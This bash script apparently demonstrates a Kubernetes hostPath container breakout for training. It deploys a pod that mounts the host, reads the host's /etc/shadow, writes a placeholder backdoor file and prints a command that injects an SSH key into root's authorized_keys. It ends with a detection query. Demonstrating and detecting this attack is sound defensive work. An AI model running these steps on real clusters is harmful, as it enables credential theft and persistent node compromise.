#!/usr/bin/env bash
echo "=== HostPath Volume Breakout ==="
echo ""
echo "--- Step 1: Deploy pod with hostPath mount ---"
kubectl apply -f host-writer-pod.yaml
kubectl wait --for=condition=Ready pod/host-writer --timeout=60s

echo ""
echo "--- Step 2: Read host /etc/shadow ---"
kubectl exec host-writer -- cat /host/etc/shadow 2>/dev/null | head -5

echo ""
echo "--- Step 3: Write cron backdoor on host ---"
echo "(Demo only - writing to host cron.d)"
kubectl exec host-writer -- sh -c 'echo "# DEMO BACKDOOR - would run reverse shell" > /host/tmp/demo-backdoor.txt'
kubectl exec host-writer -- cat /host/tmp/demo-backdoor.txt

echo ""
echo "--- Step 4: Show SSH key injection concept ---"
echo "An attacker would run:"
echo '  kubectl exec host-writer -- sh -c "mkdir -p /host/root/.ssh && echo ssh-key >> /host/root/.ssh/authorized_keys"'

echo ""
echo "--- Step 5: Pod deletion does not remove persistence ---"
echo "kubectl delete pod host-writer"
echo "# Cron job and SSH keys remain on the node!"

echo ""
echo "--- Detection ---"
echo 'kubectl get pods -A -o json | jq ".items[] | select(.spec.volumes[]?.hostPath) | .metadata.name"'
